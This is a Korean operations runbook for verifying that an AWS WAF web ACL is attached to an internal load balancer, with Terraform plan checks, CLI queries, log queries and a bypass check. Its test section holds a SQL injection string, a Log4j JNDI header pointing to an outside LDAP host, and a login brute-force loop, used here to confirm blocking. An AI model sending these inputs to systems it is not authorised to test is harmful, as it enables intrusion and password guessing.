# WAF ↔ ALB 연결 확인 절차 (WBS 3.6)

코드: `terraform/modules/web_application_firewall/waf.tf`

## 0. 구성 요약

| 항목 | 값 |
|---|---|
| Web ACL | `cnb-web-acl`, 범위 `REGIONAL`, 기본 동작 allow |
| 관리형 룰 그룹 | `AWSManagedRulesCommonRuleSet`(10), `AWSManagedRulesSQLiRuleSet`(20), `AWSManagedRulesKnownBadInputsRuleSet`(30) |
| 속도 기반 룰 | `login-rate-limit`(40): 경로가 `/login.php`로 끝나는 POST 요청(로그인 시도)을 같은 IP 기준 60초에 10회 넘게 보내면 차단 |
| 차단 응답 | 기본 403 |
| 로그 | CloudWatch 로그 그룹 `aws-waf-logs-cnb`(3.2) |

## 1. 사전 조건

- 3.1의 내부 ALB와 3.2 로깅 모듈이 main에 병합돼 있어야 한다. WAF는 EC2에 직접 붙지 않는다.
- 루트 `main.tf`의 `module "web_application_firewall"`에 두 줄을 연결한다.

```hcl
load_balancer = { arn = module.<3.1 모듈>.<ALB ARN output> }
log_group     = { arn = module.logging.log_groups["web_application_firewall"].arn }
```

## 2. plan 확인 (완료 판정)

`terraform plan` 결과에 아래 세 리소스가 모두 나와야 한다.

- `module.web_application_firewall.aws_wafv2_web_acl.web_acl`: 룰 4개, `scope = "REGIONAL"`
- `module.web_application_firewall.aws_wafv2_web_acl_association.load_balancer[0]`
- `module.web_application_firewall.aws_wafv2_web_acl_logging_configuration.web_acl[0]`

`[0]`이 없으면 `load_balancer` 또는 `log_group`이 연결되지 않은 것이다.

## 3. apply 후 연결 확인

ALB ARN과 Web ACL ARN을 변수에 담는다.

```bash
WEB_ACL_ARN=$(terraform -chdir=terraform output -raw web_acl_arn)
```

```bash
ALB_ARN=$(aws elbv2 describe-load-balancers --query "LoadBalancers[?Scheme=='internal'].LoadBalancerArn | [0]" --output text)
```

ALB 쪽에서 연결된 Web ACL을 조회한다. 이름이 `cnb-web-acl`이면 연결된 것이다.

```bash
aws wafv2 get-web-acl-for-resource --resource-arn "$ALB_ARN" --query "WebACL.Name"
```

Web ACL 쪽에서 연결된 ALB 목록을 조회한다.

```bash
aws wafv2 list-resources-for-web-acl --web-acl-arn "$WEB_ACL_ARN" --resource-type APPLICATION_LOAD_BALANCER
```

로깅 대상이 `aws-waf-logs-cnb`인지 확인한다.

```bash
aws wafv2 get-logging-configuration --resource-arn "$WEB_ACL_ARN" --query "LoggingConfiguration.LogDestinationConfigs"
```

콘솔에서는 WAF & Shield → Web ACLs(리전 서울) → `cnb-web-acl` → Associated AWS resources 탭을 캡처한다.

## 4. 동작 확인 (VPN 접속 상태에서)

`ALB_DNS`는 내부 ALB의 DNS 이름이다.

```bash
ALB_DNS=$(aws elbv2 describe-load-balancers --load-balancer-arns "$ALB_ARN" --query "LoadBalancers[0].DNSName" --output text)
```

| 시험 | 명령 | 기대 결과 | 걸리는 룰 |
|---|---|---|---|
| 정상 요청 | `curl -s -o /dev/null -w "%{http_code}\n" "http://$ALB_DNS/"` | 200 또는 302 | - |
| SQL 인젝션 | `curl -s -o /dev/null -w "%{http_code}\n" "http://$ALB_DNS/?id=1%27%20OR%20%271%27=%271"` | 403 | `AWSManagedRulesSQLiRuleSet` |
| Log4j 입력 | `curl -s -o /dev/null -w "%{http_code}\n" -H 'X-Api-Version: ${jndi:ldap://example.com/a}' "http://$ALB_DNS/"` | 403 | `AWSManagedRulesKnownBadInputsRuleSet` |
| 로그인 속도 제한 | 아래 반복 명령 | 앞쪽은 200 또는 302, 이후 403 | `login-rate-limit` |

```bash
for i in $(seq 1 30); do curl -s -o /dev/null -w "%{http_code} " -X POST -d "username=admin&password=wrong$i&Login=Login" "http://$ALB_DNS/login.php"; sleep 1; done; echo
```

속도 기반 룰은 집계에 수십 초 지연이 있어 11번째 요청에서 바로 막히지 않을 수 있다. 403이 나오기 시작하는 시점을 기록한다.

정상 요청이 403이면 관리형 룰 오탐이다. 로그에서 `terminatingRuleId`와 `ruleGroupList`의 하위 룰 이름을 확인해 4.2 예외 처리 목록에 넣는다.

## 5. 로그 확인

CloudWatch Logs Insights에서 `aws-waf-logs-cnb`를 선택하고 실행한다.

```text
fields @timestamp, httpRequest.clientIp, httpRequest.uri, action, terminatingRuleId
| filter action = "BLOCK"
| sort @timestamp desc
| limit 20
```

4단계에서 받은 403 하나하나가 BLOCK 기록과 1:1로 맞으면 완료다. 이 화면을 5.2 증빙으로 캡처한다.

## 6. 우회 경로 확인

ALB를 거치지 않고 웹서버 사설 IP로 직접 요청하면 WAF를 지나지 않는다. 3.1의 웹서버 보안 그룹이 ALB 보안 그룹에서 온 요청만 허용하는지 확인한다(시나리오8).

```bash
curl -s -m 5 -o /dev/null -w "%{http_code}\n" "http://<웹서버 사설 IP>/"
```

시간 초과(000)면 정상이다. 응답이 오면 WAF 우회 경로가 열려 있는 것이므로 3.1 담당자에게 알린다.
